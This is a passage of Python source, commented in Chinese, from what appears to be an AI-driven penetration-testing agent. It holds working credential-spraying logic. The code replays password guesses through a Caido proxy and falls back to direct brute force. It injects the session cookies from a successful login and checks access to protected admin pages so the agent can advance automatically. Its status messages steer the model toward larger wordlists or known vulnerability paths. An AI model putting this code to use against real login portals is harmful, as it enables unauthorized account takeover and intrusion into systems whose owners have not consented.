                from . import caido_replay as _cr
                rr = _cr.spray_creds(t.get("url") or "", creds, delay=_delay,
                                     max_attempts=_per, timeout=20.0)
            except Exception as exc:  # noqa: BLE001
                logger.debug("cred_spray_replay_failed", error=str(exc)[:120])
                rr = None
            if rr and rr.get("ok") and int(rr.get("attempts") or 0) > 0:
                # 502/503/504 是**代理网关**的错误页，不是目标响应：Caido 里没有可用原文
                # 或代理连不上时，重放会"3 次就停"。这种情况必须回退直连爆破，
                # 否则等于什么都没做（2026-12-02 sess_vewqon19 实测三轮 502/9123B）。
                if str(rr.get("stop") or "") == "unreachable":
                    logger.info("cred_spray_replay_unreachable_fallback",
                                url=t.get("url"), attempts=rr.get("attempts"))
                else:
                    rr["mode"] = mode
                    rr["transport"] = "caido_replay"
                    r = rr
                    logger.info("cred_spray_via_replay", url=t.get("url"),
                                attempts=rr.get("attempts"), found=bool(rr.get("found")))
                    # 重放命中时把 Set-Cookie 注入会话：否则后续 confirm_*/http_request
                    # 带着空会话访问后台，只会看到登录跳转页（2026-12-04 线上实测）。
                    _ck = dict((rr.get("hit") or {}).get("cookies") or {})
                    if _ck:
                        try:
                            _saved = client.set_cookies(session, _ck, url=t.get("url") or "")
                            logger.info("cred_spray_replay_session_saved",
                                        session=session, set=_saved.get("set"))
                        except Exception as _exc:  # noqa: BLE001
                            logger.warning("cred_spray_replay_session_failed",
                                           error=str(_exc)[:120])
        if r is None:
            r = spray(client, t, creds, delay=_delay, max_attempts=_per, session=session)
        r["mode"] = mode
        out["results"].append(r)
        if r.get("found"):
            # 命中时把"登录口 URL + 会话名"一起带出来：后续请求必须复用同一 session，
            # 否则 cookie 不在手里，模型会以为还得再爆破一次。
            out.update(found=True,
                       hit={**(r.get("hit") or {}), "url": t.get("url", ""), "session": session},
                       probe=r.get("probe"))
            # 命中 ≠ 会话建立：前台登录口也会回 200+Set-Cookie，但进不了后台。
            # 这里用登录状态机做一次“新 Cookie + 受保护页 200”判定，结论随 payload 上抛，
            # 让 executor 的自动推进只在真会话上动作（2026-12-06 strixp0c 教训）。
            try:
                from . import session_login as _sl

                _hit = r.get("hit") or {}
                _ls = _sl.login(client, login_url=str(t.get("url") or ""),
                                user=str(_hit.get("user") or ""),
                                password=str(_hit.get("pass") or ""),
                                session=session,
                                verify_url=str((t.get("verify_paths") or [""])[0] or ""))
                r["login_session"] = _ls
                out["login_session"] = _ls
                out["login_ok"] = bool(_ls.get("ok"))
                out["login_reason"] = str(_ls.get("reason") or "")
                if not _ls.get("ok"):
                    logger.info("cred_spray_login_rejected", reason=_ls.get("reason"),
                                session=session, url=t.get("url"))
            except Exception as _exc:  # noqa: BLE001
                logger.warning("cred_spray_login_check_failed", error=str(_exc)[:140])
            break
        if r.get("stop") in ("locked", "captcha", "unreachable", "budget"):
            # unreachable 也要往上冒：否则"全打不通"会被外层写成"均未命中"（2026-11-29）；
            # budget 同理：截断的爆破不能当成"字典已试完"（2026-12-03 线上实测）。
            out.update(stop=r.get("stop"), probe=r.get("probe"))
    if not out.get("probe"):
        # 文案必须与实际尝试次数一致：2026-12-01 出现"stop=unreachable、attempts=0"
        # 却写"1 个登录口 × 1987 组候选均未命中"的自相矛盾结论。
        _att = sum(int((r or {}).get("attempts") or 0) for r in out["results"])
        _stops = [str((r or {}).get("stop") or "") for r in out["results"] if isinstance(r, dict)]
        if _att == 0:
            _why = "登录口 URL 不可用或页面不是登录表单" if "unreachable" in _stops else "没有发起尝试"
            out["probe"] = (f"弱口令未发起：识别到 {len(targets)} 个登录口、{len(creds)} 组候选，"
                            f"但实际尝试 0 次（{_why}）。先确认登录口 URL 与表单字段再重试，"
                            "不要把这次结果当成“口令不存在”")
        elif "unreachable" in _stops:
            out["probe"] = (f"弱口令探测中断：{len(targets)} 个登录口，共尝试 {_att} 次后目标不可达"
                            "（status=0/异常）。这是网络层失败，不能判为“口令不存在”")
        elif "budget" in _stops:
            out["probe"] = (f"弱口令探测被时间预算截断：{len(targets)} 个登录口 × {len(creds)} 组候选，"
                            f"实际只试了 {_att} 次（未命中、未锁定）。"
                            "这不等于字典里没有正确口令；继续自动跑大概率仍超时，"
                            "应先向用户要账号/口令，或改用 medium 档定向继续")
        else:
            out["probe"] = (f"弱口令探测结束：{len(targets)} 个登录口 × {len(creds)} 组候选，"
                            f"实际尝试 {_att} 次均未命中，也未触发锁定；"
                            "可考虑 medium 字典或改从已知漏洞路径切入")
    return out
